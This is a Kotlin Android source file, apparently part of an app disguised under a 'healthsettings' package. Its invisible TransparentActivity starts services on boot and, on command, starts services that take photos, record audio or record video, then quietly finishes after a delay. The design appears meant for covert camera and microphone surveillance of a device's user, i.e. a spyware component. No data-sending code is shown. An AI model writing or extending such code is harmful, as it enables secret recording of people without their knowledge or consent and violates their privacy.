package com.project.healthsettings

import android.content.Intent
import android.os.Bundle
import androidx.activity.ComponentActivity

class TransparentActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        val action = intent.getStringExtra("action") ?: "take_photo"
        
        when (action) {
            "boot_start" -> {
                val serviceIntent = Intent(this, MainForegroundService::class.java)
                if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                    startForegroundService(serviceIntent)
                } else {
                    startService(serviceIntent)
                }
            }
            "record_audio", "take_photo", "record_video" -> {
                val duration = intent.getIntExtra("duration", 10)
                val serviceClass = when(action) {
                    "record_audio" -> AudioService::class.java
                    "record_video" -> VideoService::class.java
                    else -> CameraService::class.java
                }
                
                val serviceIntent = Intent(this, serviceClass).apply {
                    putExtra("from_activity", true)
                    if (action == "record_audio" || action == "record_video") {
                        putExtra("duration", duration)
                    }
                }
                
                if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                    startForegroundService(serviceIntent)
                } else {
                    startService(serviceIntent)
                }
            }
        }
        
        val duration = intent.getIntExtra("duration", 10)
        val delay = if (action == "record_audio") (duration + 5) * 1000L else 7000L
        
        android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
            finish()
        }, delay)
    }
}
